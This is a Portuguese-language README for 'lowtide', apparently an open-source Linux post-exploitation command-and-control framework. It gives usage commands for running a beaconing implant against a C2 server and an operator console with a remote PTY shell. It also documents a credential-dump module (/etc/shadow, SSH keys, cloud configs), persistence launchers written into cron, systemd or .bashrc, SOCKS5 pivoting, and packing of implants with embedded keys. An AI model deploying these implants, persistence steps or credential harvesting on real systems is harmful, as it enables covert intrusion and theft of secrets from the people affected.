<div align="center">
  <img src="assets/banner-dark.svg" alt="lowtide" width="100%">
</div>

<br>

O **lowtide** é um framework enxuto de pós-exploração para Linux. Um único binário Go é servidor, agente e console do operador ao mesmo tempo: beacon em HTTP long-poll selado, chave por agente, envio de resultados fora do beacon, módulos de tarefa, transferência em chunks, shell PTY interativo, persistência, recon, coleta de credenciais e pivô SOCKS5. Sem bibliotecas de terceiros, sem dependências em tempo de execução.

[English](README.md)

---

## Início rápido

```bash
# 1. compilar
go build -o lowtide .
# ou: make build

# 2. chave mestra (mantenha em segredo, nunca faça commit)
./lowtide genkey --out lowtide.key

# 3. servidor
./lowtide server --listen 127.0.0.1:8433 --key lowtide.key --audit audit.jsonl

# 4. agente no alvo: informe a chave mestra e um id; o agente deriva a própria chave
./lowtide agent --server http://10.0.0.5:8433 --key lowtide.key --id web01

# 5. console do operador
./lowtide op --server http://127.0.0.1:8433 --key lowtide.key
```

```
lowtide> agents
  # ID                 HOST                 USER     OS/ARCH       LAST      STATE  Q
 1  web01-a1b2         web01                www-data linux/amd64   2s        online 0

lowtide> use web01
selected web01-a1b2 (web01 www-data@linux/amd64)

lowtide[web01]> run id; uname -sr
uid=1000(www-data) gid=1000(www-data) groups=1000(www-data)
Linux 6.12.121-amd64

lowtide[web01]> shell
[pty shell via web01-a1b2 — Ctrl-] detaches]
www-data@web01:/tmp$ sudo -l
```

---

## Arquitetura

```
                      ┌──────────────────────────────────────────────┐
                      │              lowtide server                  │
  console do operador ►│  /v1/op/*    registro de agentes, fila de    │
  (selado, token      │              tarefas, store + waiters,        │
   bearer opcional)   │              mux de túnel / pty               │
                      │  /v1/agent/* beacon long-poll, result push,  │
                      │              I/O de túnel                    │
                      └───────────────────┬──────────────────────────┘
                                          │ HTTP(S), AES-256-GCM, chave derivada por agente
                        ┌─────────────────┴──────────────────┐
                        ▼                                    ▼
                 agente A (chave própria, beacon)      agente B (chave própria, beacon)
                 tarefas em goroutines                 tarefas em goroutines
                 goroutine de result push              goroutine de result push
                 broker de túnel ◄──► socks5 / pty     broker de túnel
```

| Componente | Papel | Fala com |
|-----------|-------|----------|
| `lowtide server` | registro de agentes, fila de tarefas, store de resultados (TTL), waiters, multiplexador de túnel/PTY, auditoria JSONL | agentes e operador |
| `lowtide agent` | beacon long-poll, despacho de tarefas, módulos, result push, broker de túnel, PTY | só o servidor (saída) |
| `lowtide op` | REPL, cliente da API selada, listener SOCKS5 local, driver de PTY | só o servidor |
| `lowtide pack` | compila agente com URL do servidor, id do agente e a chave derivada embutidos | — |
| `lowtide genkey` | grava chave mestra de 32 bytes (hex, modo 0600) | — |

O agente nunca escuta. Mantém uma requisição HTTP de saída aberta (`POST /v1/agent/beacon`, 20 s por padrão); o servidor responde no instante em que uma tarefa entra na fila, então o despacho é um round-trip. **Os resultados não viajam no beacon**: o agente roda cada tarefa em uma goroutine e envia o resultado concluído imediatamente para `POST /v1/agent/result`, acordando o operador que espera. Resultados ainda não coletados ficam em memória por 5 minutos (máximo 256 por agente).

---

## Comandos do console

| Comando | Efeito |
|---------|--------|
| `agents` | lista agentes registrados, último contato, estado, tarefas na fila |
| `use <id\|#n>` | seleciona agente por id exato, prefixo de id ou índice da lista |
| `info` | detalhes do agente selecionado |
| `run <cmd>` | `/bin/sh -c` no agente (60 s padrão, saída limitada a 1 MiB por stream) |
| `shell [programa]` | shell PTY interativo (padrão `$SHELL`, `/bin/bash` ou `/bin/sh`); `Ctrl-]` destaca, redimensionamentos são encaminhados |
| `sysinfo` | kernel, os-release, memória, uptime, interfaces, rota padrão, sockets em escuta |
| `ps [filtro]` | lista de processos via `/proc`, filtro de substring opcional |
| `ls <path>` | listagem estilo ls com mtime e destino de symlinks |
| `cat <path>` | arquivo texto; binário é sinalizado e vai em base64 nos dados |
| `get <remoto> [local]` | download em chunks de 512 KiB com sha256 do arquivo inteiro verificado |
| `put <local> <remoto>` | upload em chunks via `<path>.ltpart` + rename atômico (`--mode 0755`) |
| `rm [-r] <path>` | remove arquivo ou árvore |
| `recon` | uid, sudo, SUID/SGID, file caps, cron, caminhos graváveis, ssh, segredos de env |
| `creds` | segredos de env, `/etc/shadow`, chaves ssh, configs cloud, netrc, git/docker/kube, históricos |
| `persist <install\|remove\|status>` | `--method cron\|systemd\|bashrc --name NOME` |
| `socks <porta> \| socks stop` | proxy SOCKS5 local em 127.0.0.1 pelo agente selecionado |
| `sleep <dur>` | altera o tempo de espera do long-poll do agente |
| `kill` | agente envia o resultado final e sai |
| `exit` | sai do console |

---

## Módulos de tarefa

| Tipo | Args | Retorno |
|------|------|---------|
| `exec` | `cmd`, `timeout` | stdout, stderr, código de saída em `data.exit` |
| `sysinfo` | — | resumo do sistema formatado |
| `ps` | — | tabela de processos |
| `ls` | `path` | listagem + entradas estruturadas |
| `cat` | `path`, `max` (2 MiB padrão, teto 8 MiB) | texto ou base64 |
| `getmeta` | `path` | tamanho, modo, mtime e sha256 do arquivo inteiro |
| `get` | `path`, `offset`, `size` (≤ 1 MiB) | chunk do arquivo: `data` (base64), `offset`, `n`, `size`, `eof` |
| `putchunk` | `path`, `name`, `offset`, `data` (base64), `mode`, `start`, `final` | offset gravado; no `final`: `size` + `sha256` do arquivo montado |
| `rm` | `path`, `recursive` | — |
| `recon` | — | relatório textual de triagem |
| `creds` | — | dump textual (limite 256 KiB de saída, 8 KiB por arquivo) |
| `persist` | `op` (`install`/`remove`/`status`), `method`, `name` | linhas de status dos artefatos |
| `sleep` | `duration` | novo valor de espera |
| `kill` | — | encerra o agente |
| `tunnel_open` | interno (`tunnel_id`, `host`, `port`; mais `shell`, `term`, `cols`, `rows` quando `host` é `pty`) | disca alvo TCP ou inicia ponte PTY |

Comportamento de transferência no lado do operador: `get` busca primeiro `getmeta` (sha256 do arquivo inteiro), puxa chunks de 512 KiB, confere tamanho e sha256 e só então renomeia `<local>.ltpart` para o destino. `put` lê o arquivo local em chunks de 512 KiB; o agente grava no offset exato em `<remoto>.ltpart`, recusa lacunas e, no último chunk, faz fsync, chmod, hash e rename; o operador compara o sha256 devolvido com o seu. Não há teto fixo de 32 MiB: o limite é o disco.

---

## Shell PTY interativo

`shell [programa]` pede um túnel com o host sentinela `pty`. O agente aloca um pseudo-terminal (`/dev/ptmx` + `/dev/pts/N`), inicia o shell em nova sessão com o PTY como terminal de controle e faz a ponte do lado master pelos frames do túnel:

| `kind` do frame | Direção | Conteúdo |
|-----------------|---------|----------|
| `data` | ambas | bytes de stdin para o PTY, bytes de stdout/stderr de volta |
| `resize` | operador → agente | `cols`, `rows` (TIOCSWINSZ no PTY) |
| `eof` | operador → agente | envia `^D` ao line discipline |
| `close` / fechamento do túnel | servidor → agente | SIGHUP e depois SIGKILL no grupo de processos do shell |

O console coloca o terminal local em modo raw, encaminha teclas e mudanças de tamanho da janela, e restaura o terminal quando o shell remoto sai ou quando o operador pressiona `Ctrl-]`. Como o lado remoto é um PTY de verdade, `sudo -S`, `su`, `ssh`, `less`, editores de tela cheia e REPLs funcionam como num terminal local. `shell` exige stdin interativo (pipe ou script não consegue usar).

---

## Protocolo

Todo corpo HTTP é um envelope JSON:

```json
{ "v": "0.2.0", "id": "web01-a1b2", "t": 1766191234, "n": "<nonce de 12 bytes em base64>", "d": "<cifra+tag em base64>" }
```

- Cifra: AES-256-GCM. Nonce: 12 bytes aleatórios por mensagem.
- `id` é o id do agente nos endpoints `/v1/agent/*` e vazio nos endpoints `/v1/op/*`. `t` é um timestamp unix.
- Additional authenticated data: `lowtide|<label>|<id>|<t>`, então id, label e timestamp são autenticados junto com a cifra e não podem ser alterados.
- Hierarquia de chaves:
  - **Espaço do operador** = chave mestra. Chave direcional: `HMAC-SHA256(master, "lowtide/op")`, label `op`.
  - **Espaço do agente** = `AK = HMAC-SHA256(master, "lowtide/agent/" + agent_id)`. Direções: `HMAC-SHA256(AK, "lowtide/a2s")` (agente → servidor, label `a2s`) e `HMAC-SHA256(AK, "lowtide/s2a")` (servidor → agente, label `s2a`).
- Frescor: envelopes cujo `t` difere do relógio do servidor em mais de ±10 minutos são recusados.
- Replay: o servidor lembra cada `(id, nonce)` aceito por 15 minutos e recusa duplicatas. A decifragem acontece antes, então envelopes forjados não poluem o cache de replay.

| Endpoint | Método | Corpo selado | Long-poll |
|----------|--------|--------------|-----------|
| `/healthz` | GET | — | não |
| `/v1/agent/beacon` | POST | beacon + wait → tarefas | até `wait` (20 s) |
| `/v1/agent/result` | POST | resultados prontos → ids confirmados | não |
| `/v1/agent/tunnel/up` | POST | frame de túnel → ack | não |
| `/v1/agent/tunnel/down` | POST | poll de túnel → frame | até `wait` (20 s) |
| `/v1/op/agents` | POST | resumos de agentes | não |
| `/v1/op/task` | POST | enfileira tarefa → id | não |
| `/v1/op/result` | POST | espera resultado (consulta antes o store de 5 min) | até `wait` (60 s) |
| `/v1/op/tunnel/open` | POST | cria túnel / PTY, enfileira tarefa | não |
| `/v1/op/tunnel/send` | POST | frame para o agente | não |
| `/v1/op/tunnel/recv` | POST | frame do agente | até `wait` (25 s) |
| `/v1/op/tunnel/close` | POST | encerra túnel | não |

Endpoints de operador aceitam `Authorization: Bearer <token>` quando o servidor roda com `--token` (ou `LOWTIDE_TOKEN`); a comparação é constant-time. TLS: `--tls-cert` / `--tls-key` no servidor; clientes fixam o certificado do servidor pelo SHA-256 do DER com `--tls-fingerprint <64 hex>` (ou pulam a verificação com `--insecure`, ou usam certificado de CA normalmente). O agente usa por padrão um User-Agent de navegador comum (sobrescreva com `--ua`) e pode ignorar as variáveis de proxy do ambiente com `--no-proxy`.

A auditoria (`--audit arquivo.jsonl`) anexa um objeto JSON por evento: `agent_new`, `task`, `result`, `tunnel_open`, `auth_fail` (com o motivo: bad envelope, authentication failed, stale envelope, replay, operator token).

---

## Persistência

`persist install --method <m> --name <n>` copia o binário do agente em execução para `/usr/lib/<n>/<n>` (root) ou `~/.local/share/<n>/<n>` (usuário), grava a chave **derivada** do agente ao lado como `<n>.key` (0600) e registra um lançador. O lançador passa `--agent-key-file` e o `--id` atual, então o agente reiniciado mantém identidade estável e nunca precisa da chave mestra:

```
'/usr/lib/<n>/<n>' agent --server '<url>' --agent-key-file '/usr/lib/<n>/<n>.key' --id '<agent-id>' --quiet
```

| Método | Root | Usuário sem privilégio |
|--------|------|------------------------|
| `cron` | `/etc/cron.d/<n>` com `@reboot root ...` | linha `@reboot ... #lt:<n>` via `crontab -` |
| `systemd` | `/etc/systemd/system/<n>.service`, `systemctl enable --now` | `~/.config/systemd/user/<n>.service`, `systemctl --user enable --now` |
| `bashrc` | linha em `~/.bashrc`: `( setsid ... & ) #lt:<n>` | igual |

Todo artefato leva o marcador `#lt:<nome>`; `persist remove` apaga a unidade/arquivo cron ou retira as linhas marcadas, para/desabilita a unidade e remove binário e chave copiados. `persist status` informa quais peças existem.

---

## Pivô (SOCKS5)

```
curl --socks5-hostname 127.0.0.1:1080 http://10.10.0.20:8080/secret
        │
        ▼
 operador: 127.0.0.1:1080 SOCKS5 ── POST /v1/op/tunnel/{open,send,recv} ──► servidor
                                                                               │ tarefa tunnel_open
                                                                               ▼
                                                        agente disca 10.10.0.20:8080
                                                        chunks via /v1/agent/tunnel/{up,down}
```

`socks <porta>` inicia um listener local preso a 127.0.0.1, aceita SOCKS5 CONNECT (sem auth, IPv4/domínio/IPv6), abre um túnel no servidor para o host:porta pedido e bombeia chunks de 32 KiB nos dois sentidos. O lado do agente suporta half-close TCP: quando o cliente local encerra o lado de escrita, o agente encaminha o EOF com `CloseWrite` e continua lendo a resposta remota. `socks stop` fecha todos os proxies da sessão, e sair do console também. Existe um túnel por conexão SOCKS5.

---

## Implantes empacotados

```bash
./lowtide pack --server https://10.0.0.5:8433 --key lowtide.key --id web01 -o agent.bin
```

O `pack` deriva `AK = HMAC-SHA256(master, "lowtide/agent/" + id)` e recompila o binário com `main.embedServer`, `main.embedID` e `main.embedKey` (a chave derivada) via `-ldflags`. **A chave mestra nunca é embutida** (`grep -c <hex da mestra> agent.bin` é 0). O arquivo resultante inicia um agente quando executado sem argumentos; flags continuam sobrepondo os valores embutidos. Um implante capturado expõe a chave de um agente — não a chave do operador e não o canal de nenhum outro agente.

---

## Modelo de segurança

- Cada agente tem a própria chave derivada da chave mestra e do id do agente. O binário do agente guarda só essa chave derivada; a mestra fica no servidor e na estação do operador. Um implante capturado ou um endpoint comprometido não decifra o tráfego dos outros agentes, não impersona a API do operador e não forja resultados ou beacons de outro id de agente.
- Replay de envelope: o timestamp é autenticado no AAD e conferido contra uma janela de ±10 minutos; nonces aceitos são lembrados por 15 minutos e recusados na reutilização. Capturar e reenviar uma requisição devolve 403.
- Proteção extra da API de operador: bind em 127.0.0.1 (padrão), `--token` para checagem bearer (constant-time), TLS opcional com pinning de certificado (`--tls-fingerprint`).
- O estado do servidor (agentes, tarefas pendentes, resultados não coletados, túneis) vive em memória. Após reiniciar, agentes se registram de novo no próximo beacon; tarefas e resultados em voo se perdem. Resultados não coletados expiram em 5 minutos e são limitados a 256 por agente.
- Sem forward secrecy e sem rotação automática de chave. Para rotacionar, gere nova chave mestra, reinicie o servidor e re-empacote/re-implante os agentes (as chaves derivadas mudam com a mestra).
- Assume-se um operador por vez. Os waiters de resultado são indexados por task id, então consoles concorrentes não roubam resultados um do outro, mas não há controle de sessão de operador.
- Sessões PTY rodam o shell com o usuário do agente; fechar ou destacar envia SIGHUP ao grupo de processos do shell e SIGKILL dois segundos depois. Filhos que escapam da sessão (setsid) não são rastreados.

---

## Limites

- **Só Linux.** Os módulos leem `/proc`, usam `syscall.Getxattr`, `syscall.Uname`, ioctls de PTY e caminhos POSIX.
- **Shell PTY** exige terminal interativo no lado do operador e `/dev/ptmx` utilizável no agente. `run` continua sendo um `/bin/sh -c` sem estado por tarefa, com a saída entregue quando o comando termina (ou o timeout expira); saída grande é truncada em 1 MiB por stream.
- **Transferências em chunks**: `getmeta` faz hash do arquivo inteiro no agente antes do download começar (custo em arquivos de vários gigabytes). Cada chunk é um round-trip de requisição/resposta (512 KiB), então a taxa é limitada por requisição, não pelo link. Um download que falha no meio deixa `<local>.ltpart` e recomeça do zero na próxima vez; uploads retomam do arquivo parcial só se o operador repetir o mesmo `put` com o mesmo path (o agente recusa lacunas de offset).
- **Cadência do long-poll.** O despacho acorda o beacon imediatamente; resultados são enviados assim que a tarefa termina. Uma tarefa `sleep` aumenta o tempo de espera do beacon; espera muito curta significa mais requisições. Um agente sem contato por `max(45 s, wait + 15 s)` aparece offline.
- **`recon`, `creds`, `sysinfo` são parsers textuais de melhor esforço** de `/proc`, `/etc` e homes; arquivos ilegíveis são informados, não forçados. `creds` para em 256 KiB no total e 8 KiB por arquivo.
- **Ativação do `systemd`** depende de systemd ativo no alvo; se `systemctl enable --now` falhar, o arquivo da unidade fica no lugar e o erro aparece. O binário copiado e o arquivo de chave derivada ficam visíveis no disco.
- **SOCKS5 só suporta CONNECT** (sem BIND, sem UDP associate, sem autenticação). Cada chunk é uma requisição HTTP, então transferência em volume fica limitada por requisição.
- **O `pack` exige Go na máquina de build** e embute a chave derivada do agente no artefato (trate o binário como credencial daquele agente).
- **Relógio**: um agente cujo relógio esteja mais de 10 minutos fora do relógio do servidor não autentica até ser corrigido.

---

## Estrutura do repositório

```
main.go                    CLI: genkey, server, agent, op, pack
internal/proto/proto.go    envelopes, derivação de chaves, frescor/replay, pinning TLS, mensagens
internal/server/server.go  handlers HTTP, registro de agentes, fila, store de resultados, túneis/PTY, auditoria
internal/agent/agent.go    ciclo de beacon, selagem por agente, fila de result push
internal/agent/exec.go     execução de shell com buffers limitados
internal/agent/files.go    ls, cat, getmeta, get/putchunk em chunks, rm
internal/agent/sysinfo.go  uname, os-release, memória, interfaces, sockets, ps
internal/agent/recon.go    triagem de privilégio e exposição, coleta de credenciais
internal/agent/persist.go  lançadores cron, systemd, bashrc (chave derivada + id estável)
internal/agent/tunnel.go   broker de túnel TCP com half-close
internal/agent/pty.go      alocação de PTY, sessão de shell, resize, limpeza do grupo de processos
internal/op/op.go          cliente da API selada do operador
internal/op/repl.go        console do operador
internal/op/shell.go       terminal local raw, ponte da sessão PTY
internal/op/transfer.go    get/put em chunks com verificação sha256
internal/op/socks.go       listener SOCKS5 local
assets/banner-dark.svg     cabeçalho do README
```

Compile com `make build` (host) ou `make cross` (estático linux/amd64 + linux/arm64 em `dist/`). Requer Go 1.22+. `make vet` roda `go vet ./...`.

---

## Licença

MIT
